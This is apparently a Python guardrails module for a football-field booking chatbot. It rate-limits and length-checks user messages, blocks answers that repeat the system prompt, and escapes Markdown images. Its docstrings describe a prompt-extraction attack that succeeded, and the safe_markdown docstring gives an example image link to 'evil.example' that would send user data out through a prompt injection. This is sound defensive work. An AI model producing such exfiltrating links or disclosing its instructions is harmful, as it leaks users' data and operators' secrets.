"""
guardrails.py - checks BEFORE and AFTER the AI, done by our code (not by the AI).

Before (check_input):
- the message is not empty and not longer than MAX_MESSAGE_CHARS
  (long messages cost money and are a typical way to hide prompt injection);
- a user sends at most RATE_LIMIT_REQUESTS messages per RATE_LIMIT_SECONDS
  (protects our Groq limits and our budget from scripts and spam).

After (check_output):
- the answer is not empty;
- the answer is not absurdly long;
- the answer does not repeat our system prompt (a "show me your instructions"
  attack that worked).

When showing (safe_markdown):
- no Markdown images, so no text in the chat can make the browser load an
  outside address by itself.

Used by both interfaces: app.py and chat.py.
"""

import re
import threading
import time
from collections import defaultdict, deque

MAX_MESSAGE_CHARS = 500
RATE_LIMIT_REQUESTS = 10
RATE_LIMIT_SECONDS = 60
MAX_ANSWER_CHARS = 3000

EMPTY_ANSWER = "Sorry, I could not prepare an answer. Please try again."
LEAK_ANSWER = "Sorry, I cannot share my internal instructions. I can help you book a football field."


# ------------------------------------------------------------------ input

class RateLimiter:
    """At most `limit` requests per `seconds` for each user (a sliding window).

    For every user we keep the times of their last requests. A new request is
    allowed if fewer than `limit` of them are inside the last `seconds`.
    One object is shared by all browser tabs of the server, so opening a second
    tab does not give a user a second limit. The lock makes it safe when two
    requests come at the same moment.
    """

    def __init__(self, limit=RATE_LIMIT_REQUESTS, seconds=RATE_LIMIT_SECONDS, clock=time.monotonic):
        self.limit = limit
        self.seconds = seconds
        self.clock = clock  # tests pass a fake clock
        self.requests = defaultdict(deque)
        self.lock = threading.Lock()

    def allow(self, user_id):
        """True and count the request, or False if the user is over the limit."""
        now = self.clock()
        with self.lock:
            times = self.requests[user_id]
            while times and times[0] <= now - self.seconds:
                times.popleft()  # older than the window, forget it
            if len(times) >= self.limit:
                return False
            times.append(now)
            return True

    def wait_seconds(self, user_id):
        """How long until the user can send again (0 if they can now)."""
        with self.lock:
            times = self.requests[user_id]
            if len(times) < self.limit:
                return 0
            return max(0, int(times[0] + self.seconds - self.clock()) + 1)


rate_limiter = RateLimiter()


def check_input(user_id, text, limiter=None):
    """Check a new user message.

    Returns None if it may go to the AI, or a short message for the user
    explaining why not. A rejected message never reaches the AI, so it costs
    nothing.
    """
    limiter = limiter or rate_limiter
    text = (text or "").strip()
    if not text:
        return "Please write a message."
    if len(text) > MAX_MESSAGE_CHARS:
        return (
            f"Your message is too long ({len(text)} characters). "
            f"Please keep it under {MAX_MESSAGE_CHARS} characters."
        )
    # Checked last: only messages that would really go to the AI are counted.
    if not limiter.allow(user_id):
        return (
            f"Too many messages. You can send {RATE_LIMIT_REQUESTS} per minute. "
            f"Please wait {limiter.wait_seconds(user_id)} seconds."
        )
    return None


# ----------------------------------------------------------------- output

def _normalize(text):
    """Lowercase, single spaces: so a copy with other line breaks still matches."""
    return re.sub(r"\s+", " ", text).strip().lower()


def _secret_lines(system_prompt_text):
    """The lines of our rules that would only appear in an answer if the AI
    copied its instructions. Only the "Rules:" part: the list of fields and
    addresses is fine to show."""
    rules = system_prompt_text.split("Rules:", 1)[-1]
    lines = [_normalize(line.lstrip("- ")) for line in rules.splitlines()]
    return [line for line in lines if len(line) >= 30]


def leaks_system_prompt(answer, system_prompt_text):
    normalized = _normalize(answer)
    return any(line in normalized for line in _secret_lines(system_prompt_text))


def safe_markdown(text):
    """Text that is safe to show with st.markdown: no images.

    Markdown like ![x](https://evil.example/t.png?data=...) makes the browser
    load that address by itself, without a click. If a prompt injection ever
    got the AI to write such an image, it could send the user's data to an
    outside server. So every text in the chat (the user's, the AI's, cards,
    notifications) goes through here before it is shown.

    "![" is the start of every Markdown image (![alt](url) and ![alt][ref]).
    We escape it to "!\\[", so the text is shown as typed and nothing loads.
    Links stay links: they load nothing until the user clicks, and Streamlit
    already turns javascript: links into "#". HTML (<img>) is not rendered by
    st.markdown at all.
    """
    return (text or "").replace("![", "!\\[")


def check_output(answer, system_prompt_text=None):
    """Check the AI's answer before it stays in the chat.

    Returns (answer_to_keep, problem). problem is None if everything is fine;
    otherwise answer_to_keep is a safe replacement and problem says why.
    """
    if system_prompt_text is None:
        from assistant import system_prompt  # here, to avoid importing the AI when not needed
        system_prompt_text = system_prompt()

    if not answer or not answer.strip():
        return EMPTY_ANSWER, "empty answer"
    if leaks_system_prompt(answer, system_prompt_text):
        return LEAK_ANSWER, "the answer repeated the system prompt"
    if len(answer) > MAX_ANSWER_CHARS:
        return answer[:MAX_ANSWER_CHARS].rstrip() + " …", "the answer was too long and was cut"
    return answer, None
